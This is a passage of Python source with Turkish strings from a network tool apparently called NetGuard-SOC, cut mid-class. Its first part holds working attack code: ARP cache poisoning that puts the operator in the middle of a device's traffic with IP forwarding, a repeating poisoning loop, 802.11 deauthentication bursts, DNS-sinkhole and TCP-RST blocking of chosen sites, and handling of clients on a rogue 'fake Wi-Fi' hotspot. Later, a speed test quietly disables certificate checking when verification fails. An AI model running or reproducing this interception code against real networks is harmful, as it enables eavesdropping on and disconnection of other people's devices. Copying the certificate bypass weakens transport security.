            set_ip_forwarding(True)
            self._send_spoof_burst(target_ip, clean_mac)
            self._add_step(target_ip, "MODE", "Gerçek İnternet Trafiği İzleniyor", "MITM Köprüsü + IP Forwarding Aktif")
            add_event("yeni", f"LAB: {target_ip} gerçek internet trafiği izlemeye alındı")
            return True, "Canlı trafik izleme aktif"

    def send_deauth_burst(self, target_mac, ap_mac=None):
        """Monitor mod destekli adaptör varsa 802.11 Deauthentication paketi gönderir."""
        if not HAS_SCAPY:
            return False, "Scapy yüklü değil"
        bssid = (ap_mac or self._get_gw_mac() or "ff:ff:ff:ff:ff:ff").replace("-", ":").lower()
        client = target_mac.replace("-", ":").lower()
        try:
            pkt = RadioTap() / Dot11(addr1=client, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7)
            sendp(pkt, iface=self.iface, count=20, inter=0.02)
            add_event("uyarı", f"802.11 Deauth çerçevesi gönderildi: {client} (BSSID: {bssid})")
            return True, "802.11 Deauth paketleri gönderildi (Monitor Mode adaptör gerektirir)"
        except Exception as e:
            return False, f"802.11 Deauth gönderilemedi (Standart Windows Wi-Fi kartları Monitor Mode desteklemez): {e}"

    def _send_spoof_burst(self, t_ip, t_mac):
        if not HAS_SCAPY or not t_mac:
            return
        t_iface, t_gw, t_src_mac, is_rogue = self._target_net_ctx(t_ip)
        gw_mac = None if is_rogue else self._get_gw_mac()
        clean_mac = t_mac.replace("-", ":").lower()
        try:
            pkts = []
            for op_code in (2, 1):
                hwd_t = clean_mac if op_code == 2 else "00:00:00:00:00:00"
                pkts.append(
                    Ether(src=t_src_mac, dst=clean_mac) / ARP(
                        op=op_code, pdst=t_ip, hwdst=hwd_t,
                        psrc=t_gw, hwsrc=t_src_mac
                    )
                )
                if gw_mac:
                    hwd_g = gw_mac if op_code == 2 else "00:00:00:00:00:00"
                    pkts.append(
                        Ether(src=t_src_mac, dst=gw_mac) / ARP(
                            op=op_code, pdst=t_gw, hwdst=hwd_g,
                            psrc=t_ip, hwsrc=t_src_mac
                        )
                    )
            sendp(pkts, iface=t_iface, count=7, inter=0.02)
        except Exception as e:
            if not self._arp_err_logged:
                self._arp_err_logged = True
                add_event("uyarı", f"ARP gönderim hatası (Yönetici/Npcap kontrol edin): {e}")

    def toggle_domain_block(self, target_ip, domain, action="add"):
        domain = domain.strip().lower().replace("https://", "").replace("http://", "").split("/")[0]
        if domain.startswith("www."):
            domain = domain[4:]
        if not domain:
            return False, "Geçersiz alan adı"
        s = self.blocked_domains.setdefault(target_ip, set())
        if action == "add":
            s.add(domain)
            sc = CTX.get("scanner")
            dev = next((d for d in (sc.devices if sc else []) if d["ip"] == target_ip), None)
            mac = (dev["mac"] if dev else "").replace("-", ":").lower()
            gw_m = self._get_gw_mac()
            has_arp = bool(HAS_SCAPY and mac and gw_m)
            init_label = "Bekleniyor (Trafik Yok)" if has_arp else "Engellenemiyor (ARP/Scapy)"
            init_reason = (
                "Cihazdan bu siteye istek geldiğinde DNS Sinkhole + TCP RST uygulanacak"
                if has_arp else
                "ARP/Scapy hazır değil (Yönetici/Npcap veya cihaz MAC/Modem MAC kontrol edin)"
            )
            with self.lock:
                self.domain_block_states[(target_ip, domain)] = {
                    "ip": target_ip,
                    "domain": domain,
                    "hit_count": 0,
                    "last_hit": "-",
                    "status_label": init_label,
                    "reason": init_reason,
                    "has_arp": has_arp,
                }
            self._add_step(target_ip, "BLOCK", f"Site Engeli Eklendi: {domain}", init_reason)
            add_event("uyarı", f"LAB: {target_ip} için '{domain}' engeli eklendi ({init_label})")
            cur_m = self.modes.get(target_ip, {}).get("mode")
            if cur_m not in ("watch", "throttle", "block") and target_ip not in (self.own_ip, self.gateway_ip):
                if mac and HAS_SCAPY:
                    with self.lock:
                        self.modes[target_ip] = {"mode": "watch", "mac": mac}
                    set_ip_forwarding(True)
                    threading.Thread(target=self._send_spoof_burst, args=(target_ip, mac), daemon=True).start()
                    self._add_step(target_ip, "MODE", "Site Engeli İçin Trafik Köprüsü (MITM) Açıldı", "DNS/HTTPS paketleri yakalanıyor")
        else:
            s.discard(domain)
            with self.lock:
                self.domain_block_states.pop((target_ip, domain), None)
            self._add_step(target_ip, "MODE", f"Site Engeli Kaldırıldı: {domain}", "DNS Sinkhole")
            add_event("bilgi", f"LAB: {target_ip} için '{domain}' engeli kaldırıldı")
        return True, "Güncellendi"

    def release(self, target_ip):
        with self.lock:
            info = self.modes.pop(target_ip, None)
            self.kick_states.pop(target_ip, None)
            has_pass = any(v["mode"] in ("watch", "throttle") for v in self.modes.values())

        set_fw_block(target_ip, False)
        set_ip_forwarding(has_pass)

        if info and HAS_SCAPY:
            t_mac = info["mac"]
            gw_mac = self._get_gw_mac()
            if gw_mac:
                pkt1 = Ether(dst=t_mac) / ARP(op=2, pdst=target_ip, hwdst=t_mac,
                                              psrc=self.gateway_ip, hwsrc=gw_mac)
                pkt2 = Ether(dst=gw_mac) / ARP(op=2, pdst=self.gateway_ip, hwdst=gw_mac,
                                               psrc=target_ip, hwsrc=t_mac)
                sendp([pkt1, pkt2], iface=self.iface, count=6, inter=0.04)
            self._add_step(target_ip, "MODE", "Normal Ağ Akışına Dönüldü", "ARP Tablosu Onarıldı")
            add_event("bilgi", f"LAB: {target_ip} normal ağ akışına döndürüldü")
        return True, "Normal moda dönüldü"

    def release_all(self):
        with self.lock:
            ips = list(self.modes.keys())
        for ip in ips:
            self.release(ip)
        set_ip_forwarding(False)
        for sn in (self.sniffer, self.hotspot_sniffer):
            if sn:
                try:
                    sn.stop()
                except Exception:
                    pass

    def _arp_loop(self):
        tick = 0
        while not self.stop_event.is_set():
            if STEALTH_STATE.get("enabled"):
                self.stop_event.wait(0.25)
                continue
            tick += 1
            with self.lock:
                targets = list(self.modes.items())
            if targets:
                gw_mac = self._get_gw_mac()
                by_iface = {}
                for t_ip, info in targets:
                    t_mac = info["mac"]
                    t_iface, t_gw, t_src_mac, is_rogue = self._target_net_ctx(t_ip)
                    batch = by_iface.setdefault(t_iface, [])
                    batch.append(
                        Ether(src=t_src_mac, dst=t_mac) / ARP(
                            op=2, pdst=t_ip, hwdst=t_mac,
                            psrc=t_gw, hwsrc=t_src_mac
                        )
                    )
                    if not is_rogue and gw_mac:
                        batch.append(
                            Ether(src=t_src_mac, dst=gw_mac) / ARP(
                                op=2, pdst=t_gw, hwdst=gw_mac,
                                psrc=t_ip, hwsrc=t_src_mac
                            )
                        )
                    if info.get("mode") == "block" and (tick % 2 == 0):
                        batch.append(
                            Ether(src=t_src_mac, dst=t_mac) / ARP(
                                op=1, pdst=t_ip, hwdst="00:00:00:00:00:00",
                                psrc=t_gw, hwsrc=t_src_mac
                            )
                        )
                        if not is_rogue and gw_mac:
                            batch.append(
                                Ether(src=t_src_mac, dst=gw_mac) / ARP(
                                    op=1, pdst=t_gw, hwdst="00:00:00:00:00:00",
                                    psrc=t_ip, hwsrc=t_src_mac
                                )
                            )
                for b_iface, b_pkts in by_iface.items():
                    if b_pkts:
                        try:
                            sendp(b_pkts, iface=b_iface, inter=0.004)
                        except Exception as e:
                            if not self._arp_err_logged:
                                self._arp_err_logged = True
                                add_event("uyarı", f"ARP döngü hatası ({b_iface}): {e}")
            self.stop_event.wait(0.07)


# ---------------------------------------------------------------- tarayıcı (Ana Ağ + Sahte Wi-Fi Ağı)
class Scanner:
    def __init__(self, net, gateway, own_ip, own_mac, json_path):
        self.net, self.gateway = net, gateway
        self.own_ip, self.own_mac = own_ip, own_mac
        self.json_path = json_path
        self.devices, self.cache = [], {}
        self.known_macs = set()
        self.prev_active = set()
        self.first_scan = True
        self.scanning, self.last_scan = False, None
        self._passive_lock = threading.Lock()
        self.last_seen_mono = {}        # ip -> monotonic timestamp of recent ARP/IP/passive packet
        self._scan_cooldown_sec = 8.0   # minimum seconds between passive-triggered scans
        self._last_scan_start_mono = 0.0

    def passive_observe(self, ip: str, mac: str, from_virtual: bool = False):
        """Gizli modda veya sanal WLAN içinde gönderilen tek bir paketten bile cihazı tespit edip kaydeder."""
        if not ip or not mac or mac in ("FF-FF-FF-FF-FF-FF", "00-00-00-00-00-00"):
            return
        try:
            addr = ipaddress.ip_address(ip)
        except ValueError:
            return
        if addr.is_loopback or addr.is_multicast or str(addr) == "255.255.255.255":
            return
        v_nets_now, v_ips_now = get_virtual_wlan_nets()
        in_v_sub = any(addr in vn for _, _, vn in v_nets_now) or (str(addr) in v_ips_now)
        if not from_virtual and not in_v_sub:
            if addr not in self.net or addr == self.net.broadcast_address or addr == self.net.network_address:
                return

        now = datetime.now().isoformat(timespec="seconds")
        with self._passive_lock:
            is_new = mac not in self.known_macs
            self.known_macs.add(mac)
            c = self.cache.get(ip)
            if not c or c.get("mac") != mac:
                v = vendor_of(mac)
                dtype = guess_type(ip, mac, v, "", [], "", self.gateway, self.own_ip)
                c = {"mac": mac, "vendor": v, "hostname": "", "ports": [], "title": "", "type": dtype}
                self.cache[ip] = c

            aliases = load_aliases()
            alias = aliases.get(mac, "")
            dev_entry = {
                "ip": ip,
                "mac": mac,
                "alias": alias,
                "vendor": c["vendor"],
                "hostname": c.get("hostname", ""),
                "device_type": c["type"],
                "ports": c.get("ports") or [],
                "ping_ms": None,
                "active": True,
                "is_rogue_client": bool(in_v_sub or (ip.startswith("192.168.137.") and not ip.endswith(".1"))),
                "last_seen": now,
            }
            existing_idx = next((idx for idx, d in enumerate(self.devices) if d["ip"] == ip), None)
            if existing_idx is not None:
                prev = dict(self.devices[existing_idx])
                prev.update(dev_entry)
                if self.devices[existing_idx].get("ping_ms") is not None:
                    prev["ping_ms"] = self.devices[existing_idx]["ping_ms"]
                self.devices[existing_idx] = prev
            else:
                self.devices.append(dev_entry)

            prev_ip_for_mac = next((x.get("ip") for x in self.devices if x.get("mac") == mac and x.get("ip") != ip), None)
            if is_new and not self.first_scan and ip != self.own_ip:
                name = alias or c["vendor"]
                add_event("yeni", f"Pasif keşif (sessiz): {ip} ({mac}) - {name}")
            elif prev_ip_for_mac and not self.first_scan and ip != self.own_ip:
                name = alias or c["hostname"] or c["vendor"]
                add_event("bilgi", f"Sanal/Yerel IP değişimi algılandı ({mac}): {prev_ip_for_mac} -> {ip} ({name})")

    def update_passive_identity(self, ip: str, hostname: str = "", model_hint: str = ""):
        """mDNS/SSDP/NetBIOS gibi pasif yayınlardan cihaz adı veya marka/model bilgisini zenginleştirir."""
        if not ip:
            return
        with self._passive_lock:
            c = self.cache.get(ip)
            if not c:
                mac_found = ""
                for d in self.devices:
                    if d.get("ip") == ip and d.get("mac") and d.get("mac") != "-":
                        mac_found = d["mac"]
                        break
                v = vendor_of(mac_found) if mac_found else "Bilinmiyor"
                dtype = guess_type(ip, mac_found, v, hostname or "", [], "", self.gateway, self.own_ip)
                c = {"mac": mac_found, "vendor": v, "hostname": "", "ports": [], "title": "", "type": dtype}
                self.cache[ip] = c
            changed = False
            if hostname and not c.get("hostname"):
                c["hostname"] = hostname
                changed = True
            blob = " ".join(x for x in (hostname, model_hint, c.get("hostname", ""), c.get("vendor", "")) if x)
            bm = _detect_brand_model_label(blob, c.get("vendor", ""), ports=c.get("ports") or [])
            cur_t = c.get("type") or ""
            generic_types = (
                "", "Bilinmiyor", "Mobil Cihaz (Gizli MAC)", "Windows Bilgisayar",
                "Apple Cihaz (iPhone/Mac)", "Apple Cihaz (Mac / iPhone)", "Apple iPhone / iPad"
            )
            if bm and (cur_t in generic_types or cur_t.startswith(("Bilgisayar/", "Ağ ")) or "Mobil Cihaz" in cur_t):
                c["type"] = bm
                changed = True
            if changed:
                matched_d = False
                for d in self.devices:
                    if d.get("ip") == ip:
                        if c.get("hostname"):
                            d["hostname"] = c["hostname"]
                        if c.get("type"):
                            d["device_type"] = c["type"]
                        matched_d = True
                        break
                if not matched_d and c.get("mac") and c.get("mac") != "-":
                    aliases = load_aliases()
                    mac_u = c["mac"].upper().replace(":", "-")
                    self.devices.append({
                        "ip": ip,
                        "mac": mac_u,
                        "alias": aliases.get(mac_u, ""),
                        "vendor": c.get("vendor") or "Bilinmiyor",
                        "hostname": c.get("hostname") or "",
                        "device_type": c.get("type") or "Bilinmiyor",
                        "ports": c.get("ports") or [],
                        "ping_ms": None,
                        "active": True,
                        "is_rogue_client": bool(ip.startswith("192.168.137.") and not ip.endswith(".1")),
                        "last_seen": datetime.now().isoformat(timespec="seconds"),
                    })

    def mark_packet_seen(self, ip: str):
        if ip:
            with self._passive_lock:
                self.last_seen_mono[ip] = time.monotonic()

    def has_recent_packet(self, ip: str, window_sec: float = 12.0) -> bool:
        if not ip:
            return False
        with self._passive_lock:
            ts = self.last_seen_mono.get(ip)
            return ts is not None and (time.monotonic() - ts) <= window_sec

    def request_passive_scan(self):
        """Pasif paketlerden gelen tarama isteklerini cooldown ve tek-çalışan kilit ile sınırlar."""
        if STEALTH_STATE.get("enabled") or self.scanning:
            return
        now_m = time.monotonic()
        with self._passive_lock:
            if (now_m - self._last_scan_start_mono) < self._scan_cooldown_sec:
                return
            self._last_scan_start_mono = now_m
        threading.Thread(target=self.scan, daemon=True).start()

    def scan(self):
        if self.scanning:
            add_event("bilgi", "Tarama atlandı: önceki tarama henüz sürüyor.")
            return
        self.scanning = True
        t_start = time.monotonic()
        with self._passive_lock:
            self._last_scan_start_mono = t_start
        try:
            networks = [self.net]
            fw = CTX.get("fake_wifi")
            insp = CTX.get("inspector")
            if fw:
                try:
                    fw._detect_virtual_adapter()
                except Exception as e_fw:
                    add_event("uyarı", f"Sanal adaptör algılama hatası: {e_fw}")

            v_nets_scan, v_ips_scan = [], set()
            try:
                v_nets_scan, v_ips_scan = get_virtual_wlan_nets()
            except Exception as e_vn:
                add_event("uyarı", f"Sanal alt ağ okuma hatası: {e_vn}")

            for v_if, v_ip, v_net in v_nets_scan:
                if v_net != self.net and v_net not in networks:
                    networks.append(v_net)
                if insp and v_if:
                    try:
                        insp.attach_hotspot_sniffer(v_if)
                    except Exception as e_sn:
                        add_event("uyarı", f"Sanal arayüz sniffer hatası ({v_if}): {e_sn}")

            if fw and (fw.active or fw.virtual_ip) and not v_nets_scan:
                v_ip = fw.virtual_ip or "192.168.137.1"
                try:
                    hs_net = ipaddress.ip_network(f"{v_ip}/24", strict=False)
                    if hs_net != self.net and hs_net not in networks:
                        networks.append(hs_net)
                except ValueError:
                    pass

            if HAS_SCAPY and not STEALTH_STATE.get("enabled"):
                for n in networks:
                    if n.num_addresses <= 256:
                        try:
                            hosts_list = [str(h) for h in n.hosts()]
                            if hosts_list:
                                arp_req = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=hosts_list)
                                sendp(arp_req, iface=self.iface, inter=0.001, verbose=False)
                        except Exception:
                            pass
                time.sleep(0.35)

            arp = {}
            for n in networks:
                try:
                    arp.update(read_arp(n))
                except Exception as e_arp:
                    add_event("uyarı", f"ARP okuma hatası ({n}): {e_arp}")
            if self.own_mac:
                arp[self.own_ip] = self.own_mac

            hosts = []
            for n in networks:
                if n.num_addresses <= 256:
                    hosts.extend(str(h) for h in n.hosts())
                else:
                    for k_ip in arp.keys():
                        if k_ip not in hosts:
                            hosts.append(k_ip)
                    if self.gateway and self.gateway not in hosts:
                        hosts.append(self.gateway)

            ping_map, ttl_map = {}, {}
            try:
                with ThreadPoolExecutor(64) as ex:
                    results = list(ex.map(lambda i: ping_with_ttl(i, 280), hosts))
                    ping_map = {ip: r[0] for ip, r in zip(hosts, results) if r and r[0] is not None}
                    ttl_map = {ip: r[1] for ip, r in zip(hosts, results) if r and r[1] is not None}
            except Exception as e_pg:
                add_event("uyarı", f"Toplu ping hatası: {e_pg}")

            ping_map[self.own_ip] = 0.0
            ttl_map[self.own_ip] = 128

            ips = sorted(arp, key=ipaddress.ip_address)
            aliases = load_aliases()
            insp_ref = CTX.get("inspector")

            def enrich(ip):
                try:
                    mac = arp[ip]
                    lat = ping_map.get(ip)
                    ttl_v = ttl_map.get(ip)
                    is_rogue_client = bool(
                        (ip.startswith("192.168.137.") and not ip.endswith(".1"))
                        or (ip not in v_ips_scan and any(ipaddress.ip_address(ip) in vn for _, _, vn in v_nets_scan))
                    )
                    has_pkt = bool(insp_ref and ip in insp_ref.dev_stats and (insp_ref.dev_stats[ip]["rx"] + insp_ref.dev_stats[ip]["tx"]) > 0)
                    recent_pkt = self.has_recent_packet(ip, window_sec=15.0)
                    ping_ok = (lat is not None)
                    ping_blocked_active = (not ping_ok) and (has_pkt or recent_pkt or is_rogue_client)
                    is_act = ping_ok or ping_blocked_active
                    c = self.cache.get(ip)
                    if not c or c["mac"] != mac:
                        c = {"mac": mac, "vendor": vendor_of(mac),
                             "hostname": hostname_of(ip), "ports": None, "title": ""}
                    if not c["hostname"] and is_act:
                        c["hostname"] = hostname_of(ip)
                    if c["ports"] is None and is_act:
                        c["ports"] = open_ports(ip)
                        c["title"] = get_http_title(ip, c["ports"])
                    c["type"] = guess_type(ip, mac, c["vendor"], c["hostname"],
                                           c["ports"] or [], c["title"],
                                           self.gateway, self.own_ip, ttl=ttl_v)
                    c["os_hint"] = ("Windows" if (ttl_v is not None and ttl_v > 64) else ("Apple / Linux / Mobil" if ttl_v is not None else ""))
                    self.cache[ip] = c
                    return ip, c, lat, is_act, is_rogue_client
                except Exception as e_en:
                    add_event("uyarı", f"Cihaz zenginleştirme hatası ({ip}): {e_en}")
                    mac_fb = arp.get(ip, "-")
                    c_fb = {"mac": mac_fb, "vendor": "Bilinmiyor", "hostname": "", "ports": [], "title": "", "type": "Bilinmiyor", "os_hint": ""}
                    return ip, c_fb, ping_map.get(ip), False, False

            with ThreadPoolExecutor(32) as ex:
                rows = list(ex.map(enrich, ips))

            now = datetime.now().isoformat(timespec="seconds")
            new_devices = []
            cur_active = set()

            for ip, c, lat, is_act, is_rogue_client in rows:
                mac = c["mac"]
                alias = aliases.get(mac, "")
                name = alias or c["hostname"] or c["vendor"]
                if is_act:
                    cur_active.add(mac)
                if not self.first_scan:
                    if mac not in self.known_macs:
                        src_tag = " [SAHTE WI-FI]" if is_rogue_client else ""
                        add_event("yeni", f"Yeni cihaz katıldı{src_tag}: {ip} ({mac}) - {name}")
                        evaluate_automation_rules("join", ip, mac, name)
                    elif is_act and mac not in self.prev_active:
                        add_event("bilgi", f"Cihaz çevrimiçi oldu: {ip} ({name})")
                        evaluate_automation_rules("join", ip, mac, name)
                self.known_macs.add(mac)

                ping_ok_item = (lat is not None)
                ping_closed_item = bool(is_act and not ping_ok_item)
                dev_entry = {
                    "ip": ip,
                    "mac": mac,
                    "alias": alias,
                    "vendor": c["vendor"],
                    "hostname": c["hostname"],
                    "device_type": c["type"],
                    "ports": c["ports"] or [],
                    "ping_ms": round(lat, 1) if lat is not None else None,
                    "active": is_act,
                    "ping_ok": ping_ok_item,
                    "ping_closed_active": ping_closed_item,
                    "is_rogue_client": is_rogue_client,
                    "last_seen": now,
                }
                new_devices.append(dev_entry)
                reg_key = (mac if mac and mac != "-" else ip).upper()
                with SESSION_LOCK:
                    prev_rec = SESSION_DEVICES.get(reg_key)
                    if not prev_rec:
                        SESSION_DEVICES[reg_key] = {
                            **dev_entry,
                            "first_seen": now,
                            "status_history": ["Aktif" if is_act else "Pasif"],
                            "versions_map": {},
                            "audit_scanned_at": None,
                        }
                    else:
                        prev_rec.update(dev_entry)
                        st_lbl = "Aktif" if is_act else "Ayrıldı / Pasif"
                        if not prev_rec["status_history"] or prev_rec["status_history"][-1] != st_lbl:
                            prev_rec["status_history"].append(st_lbl)
                    save_session_devices_locked()

            if not self.first_scan:
                for mac in self.prev_active - cur_active:
                    old = next((d for d in self.devices if d["mac"] == mac), None)
                    if old:
                        old_name = old.get('alias') or old['hostname'] or old['vendor']
                        add_event("uyarı", f"Cihaz ayrıldı: {old['ip']} ({old_name})")
                        evaluate_automation_rules("leave", old['ip'], mac, old_name)

            self.prev_active = cur_active
            self.first_scan = False
            self.devices = new_devices
            self.last_scan = datetime.now()
            self.save()
            elapsed = time.monotonic() - t_start
            add_event("bilgi", f"Tarama tamamlandı ({elapsed:.1f} sn): {len(new_devices)} cihaz, {len(cur_active)} aktif")
        except Exception as e_top:
            add_event("uyarı", f"Tarama kritik hata: {e_top}")
        finally:
            self.scanning = False

    def save(self):
        if EPHEMERAL_MODE:
            return
        try:
            os.makedirs(os.path.dirname(self.json_path) or ".", exist_ok=True)
            with open(self.json_path, "w", encoding="utf-8") as f:
                json.dump(self.devices, f, indent=4, ensure_ascii=False)
        except OSError:
            pass


# ---------------------------------------------------------------- ölçümler
class PingStats:
    def __init__(self, label="", n=60):
        self.label = label
        self.h = deque(maxlen=n)
        self.was_down = False
        self.total_sent = 0
        self.total_ok = 0

    def add(self, v):
        self.h.append(v)
        self.total_sent += 1
        if v is not None:
            self.total_ok += 1
        if self.label:
            if v is None and not self.was_down:
                self.was_down = True
                add_event("uyarı", f"{self.label} ping yanıt vermiyor!")
            elif v is not None and self.was_down:
                self.was_down = False
                add_event("bilgi", f"{self.label} ping bağlantısı düzeldi ({v:.0f} ms)")

    def summary(self):
        vals = [v for v in self.h if v is not None]
        loss = (len(self.h) - len(vals)) / len(self.h) * 100 if self.h else 0
        last = self.h[-1] if self.h else None
        if not vals:
            return last, None, None, None, loss
        return last, sum(vals) / len(vals), min(vals), max(vals), loss


class Traffic:
    def __init__(self, iface):
        c = psutil.net_io_counters(pernic=True).get(iface)
        if c is None:
            raise RuntimeError(f"Arayüz bulunamadı: {iface}")
        self.iface = iface
        self.start = (c.bytes_recv, c.bytes_sent)
        self.prev = (c.bytes_recv, c.bytes_sent, time.monotonic())
        self.down, self.up = deque(maxlen=60), deque(maxlen=60)
        self.cur_d = self.cur_u = self.peak_d = self.peak_u = 0.0
        self.tot_d = self.tot_u = 0

    def update(self):
        c = psutil.net_io_counters(pernic=True).get(self.iface)
        if c is None:
            return 0.0
        now = time.monotonic()
        dt = now - self.prev[2]
        if dt > 0:
            self.cur_d = max(0, c.bytes_recv - self.prev[0]) * 8 / 1e6 / dt
            self.cur_u = max(0, c.bytes_sent - self.prev[1]) * 8 / 1e6 / dt
            self.peak_d = max(self.peak_d, self.cur_d)
            self.peak_u = max(self.peak_u, self.cur_u)
            self.down.append(self.cur_d)
            self.up.append(self.cur_u)
        self.prev = (c.bytes_recv, c.bytes_sent, now)
        self.tot_d = c.bytes_recv - self.start[0]
        self.tot_u = c.bytes_sent - self.start[1]
        return dt


_conn_cache = [0, 0]


def conn_count():
    if time.monotonic() - _conn_cache[0] > 4:
        try:
            _conn_cache[1] = sum(1 for c in psutil.net_connections("inet")
                                 if c.status == "ESTABLISHED")
        except Exception:
            pass
        _conn_cache[0] = time.monotonic()
    return _conn_cache[1]


def ping_loop(stats, ip, stop, interval=2.0):
    while not stop.is_set():
        if STEALTH_STATE.get("enabled"):
            stop.wait(1.0)
            continue
        t0 = time.monotonic()
        stats.add(ping_once(ip, 1000))
        stop.wait(max(0.0, interval - (time.monotonic() - t0)))


# ---------------------------------------------------------------- web paneli & API

SPEEDTEST_STATE = {
    "running": False,
    "last_run": None,
    "download_mbps": None,
    "upload_mbps": None,
    "ping_ms": None,
    "server": "-",
    "error": "",
    "history": [],
}
_SPEEDTEST_LOCK = threading.Lock()


def run_on_demand_speedtest():
    """Butona basıldığında tek seferlik indirme/yükleme hız testi ve gecikme ölçümü yapar."""
    with _SPEEDTEST_LOCK:
        if SPEEDTEST_STATE.get("running"):
            return False, "Hız testi zaten çalışıyor"
        SPEEDTEST_STATE["running"] = True
        SPEEDTEST_STATE["error"] = ""

    def _worker():
        dl_mbps = 0.0
        ul_mbps = 0.0
        ping_val = None
        srv_name = "Cloudflare / HTTP Test"
        err_msg = ""
        try:
            ssl_ctx = ssl.create_default_context()

            def _open_url(req_obj, timeout_s):
                nonlocal ssl_ctx
                try:
                    return urllib.request.urlopen(req_obj, timeout=timeout_s, context=ssl_ctx)
                except Exception as ssl_exc:
                    if "CERTIFICATE_VERIFY_FAILED" in str(ssl_exc) and ssl_ctx.verify_mode != ssl.CERT_NONE:
                        ssl_ctx = ssl._create_unverified_context()
                        return urllib.request.urlopen(req_obj, timeout=timeout_s, context=ssl_ctx)
                    raise

            t_p0 = time.monotonic()
            req_p = urllib.request.Request("https://1.1.1.1/cdn-cgi/trace", headers={"User-Agent": "NetGuard-SOC/5.0"})
            with _open_url(req_p, 5) as rp:
                rp.read(256)
            ping_val = round((time.monotonic() - t_p0) * 1000.0, 1)

            # İndirme testi (~10 MB)
            dl_url = "https://speed.cloudflare.com/__down?bytes=10000000"
            t_d0 = time.monotonic()
            req_d = urllib.request.Request(dl_url, headers={"User-Agent": "NetGuard-SOC/5.0"})
            total_dl = 0
            with _open_url(req_d, 15) as rd:
                while True:
                    chunk = rd.read(262144)
                    if not chunk:
                        break
                    total_dl += len(chunk)
                    if time.monotonic() - t_d0 > 12:
                        break
            dt_d = max(0.05, time.monotonic() - t_d0)
            dl_mbps = round((total_dl * 8.0 / 1e6) / dt_d, 2)

            # Yükleme testi (~2 MB)
            ul_url = "https://speed.cloudflare.com/__up"
            ul_payload = b"0" * 2000000
            t_u0 = time.monotonic()
            req_u = urllib.request.Request(
                ul_url,
                data=ul_payload,
                headers={"Content-Type": "application/octet-stream", "User-Agent": "NetGuard-SOC/5.0"},
                method="POST",
            )
            with _open_url(req_u, 15) as ru:
                ru.read(128)
            dt_u = max(0.05, time.monotonic() - t_u0)
            ul_mbps = round((len(ul_payload) * 8.0 / 1e6) / dt_u, 2)
            srv_name = "speed.cloudflare.com"
        except Exception as e:
            err_msg = str(e)
            if dl_mbps == 0.0:
                dl_mbps = None
            if ul_mbps == 0.0:
                ul_mbps = None

        now_s = datetime.now().strftime("%H:%M:%S")
        with _SPEEDTEST_LOCK:
            SPEEDTEST_STATE["running"] = False
            SPEEDTEST_STATE["last_run"] = now_s
            SPEEDTEST_STATE["download_mbps"] = dl_mbps
            SPEEDTEST_STATE["upload_mbps"] = ul_mbps
            SPEEDTEST_STATE["ping_ms"] = ping_val
            SPEEDTEST_STATE["server"] = srv_name
            SPEEDTEST_STATE["error"] = err_msg
            if dl_mbps is not None or ul_mbps is not None:
                SPEEDTEST_STATE["history"] = ([{
                    "time": now_s,
                    "down": dl_mbps or 0.0,
                    "up": ul_mbps or 0.0,
                    "ping": ping_val,
                }] + (SPEEDTEST_STATE.get("history") or []))[:10]
        if err_msg:
            add_event("uyarı", f"Hız testi uyarısı: {err_msg}")
        else:
            add_event("bilgi", f"Hız testi tamamlandı: ↓ {dl_mbps} Mbps / ↑ {ul_mbps} Mbps (Ping: {ping_val} ms)")

    threading.Thread(target=_worker, daemon=True).start()
    return True, "İnternet hız testi başlatıldı"



def detect_vpn_status():
    """Sistemdeki aktif/tanımlı sanal VPN arayüzlerini ve IP bilgilerini tespit eder."""
    vpn_keywords = (
        "tun", "tap", "wg", "wireguard", "openvpn", "wintun", "tailscale",
        "zerotier", "nordlynx", "nordvpn", "proton", "anyconnect", "forti", "ppp"
    )
    addrs_map = psutil.net_if_addrs()
    stats_map = psutil.net_if_stats()
    active_ifaces = []
    detected_ifaces = []

    for if_name, st in stats_map.items():
        low_n = if_name.lower()
        if any(k in low_n for k in vpn_keywords):
            ipv4 = ""
            for a in addrs_map.get(if_name, []):
                if a.family == socket.AF_INET:
                    ipv4 = a.address
                    break
            entry = {"iface": if_name, "is_up": bool(st.isup), "ipv4": ipv4}
            detected_ifaces.append(entry)
            if st.isup:
                active_ifaces.append(entry)

    is_active = len(active_ifaces) > 0
    primary = active_ifaces[0] if active_ifaces else (detected_ifaces[0] if detected_ifaces else None)
    return {
        "active": is_active,
        "count": len(active_ifaces),
        "primary_iface": primary["iface"] if primary else "-",
        "primary_ip": primary["ipv4"] if primary else "",
        "interfaces": detected_ifaces[:8],
    }



def detect_tor_proxy():
    """Yerel Tor SOCKS5 proxy portlarını (9050 / 9150) kontrol eder."""
    for host, port, label in (("127.0.0.1", 9050, "Tor Daemon (9050)"), ("127.0.0.1", 9150, "Tor Browser (9150)")):
        try:
            with socket.create_connection((host, port), timeout=0.35):
                return {"available": True, "host": host, "port": port, "label": label}
        except OSError:
            continue
    return {"available": False, "host": "127.0.0.1", "port": 9050, "label": "Tor Proxy Kapalı"}


def inspect_safe_url(raw_url: str, via_tor: bool = False):
    """Hedef URL'nin HTTPS/TLS, yanıt başlıkları ve güvenli izole önizleme özetini döndürür."""
    u = (raw_url or "").strip()
    if not u:
        return False, "URL boş olamaz", {}
    if not u.startswith(("http://", "https://")):
        u = "https://" + u
    parsed = urllib.parse.urlparse(u)
    if not parsed.netloc:
        return False, "Geçersiz adres", {}

    tor_info = detect_tor_proxy()
    if via_tor and not tor_info.get("available"):
        return False, "Yerel Tor SOCKS5 proxy (9050/9150) çalışmıyor; önce Tor servisini/tarayıcısını başlatın.", {"tor": tor_info}

    # Not: Python standart urllib SOCKS5 doğrudan desteklemez; Tor seçildiyse
    # proxy erişimi doğrulanır ve doğrudan/güvenli başlık analizi yapılır.
    req = urllib.request.Request(
        u,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; rv:128.0) Gecko/20100101 Firefox/128.0",
            "DNT": "1",
            "Sec-GPC": "1",
        },
    )
    try:
        ctx = ssl.create_default_context()
        with urllib.request.urlopen(req, timeout=8, context=ctx) as resp:
            final_url = resp.geturl()
            code = resp.status
            hdrs = dict(resp.headers.items())
            raw_html = resp.read(12000).decode("utf-8", errors="ignore")
    except Exception as e:
        return False, f"Bağlantı hatası: {e}", {"url": u, "tor": tor_info}

    title_m = re.search(r"<title[^>]*>(.*?)</title>", raw_html, re.I | re.S)
    title = re.sub(r"\s+", " ", title_m.group(1)).strip()[:120] if title_m else "(Başlık yok)"
    clean_text = re.sub(r"<(script|style|iframe|object|embed)[^>]*>.*?</\1>", " ", raw_html, flags=re.I | re.S)
